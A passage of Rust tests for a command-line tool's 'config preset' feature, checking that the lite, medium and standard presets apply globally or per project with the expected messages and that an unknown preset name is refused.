    assert_eq!(written.get("depth"), Some(&serde_json::json!({})));
    assert_eq!(written["subagents"]["atOnce"], 3);
}

#[test]
fn preset_medium_sits_between_lite_and_standard() {
    let sandbox = Box::new();
    let (code, out, err) = sandbox.run(&["config", "preset", "medium", "--global"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("Medium is on for every project that does not set its own. 2 polish passes, 3 judge rounds, 3 features built ahead. About 5 judge calls a run and not 8."));
    assert!(
        sandbox
            .run(&["config", "preset"])
            .1
            .contains("Now. medium. About 5 judge calls a run.")
    );
    assert!(
        sandbox
            .run(&["config"])
            .1
            .contains("Medium is on, so about 5 judge calls a run.")
    );
    assert_eq!(sandbox.run(&["config", "validate"]).1.trim(), "config ok");
    sandbox.run(&["config", "preset", "lite", "--global"]);
    assert!(sandbox.run(&["config", "preset"]).1.contains("Now. lite."));
    sandbox.run(&["config", "preset", "standard", "--global"]);
    assert!(
        sandbox
            .run(&["config", "preset"])
            .1
            .contains("Now. standard.")
    );
}

#[test]
fn preset_works_for_one_project_and_an_unknown_name_is_refused() {
    let sandbox = Box::new();
    let (code, out, err) = sandbox.run(&["config", "preset", "lite", "--local"]);
    assert_eq!(code, 0, "{err}");
    assert!(out.contains("Lite is on for this project."));
    assert_eq!(
        sandbox.run(&["config", "get", "review.rounds"]).1.trim(),
        "2"
    );
    let other = Box::new();
    assert_eq!(other.run(&["config", "get", "review.rounds"]).1.trim(), "5");
    let (code, _, err) = sandbox.run(&["config", "preset", "tiny", "--local"]);
    assert_eq!(code, 1);
    assert!(
        err.contains("There is no preset \"tiny\". The presets are lite, medium and standard.")
    );
    assert_eq!(sandbox.run(&["config", "preset", "lite"]).0, 1);
}
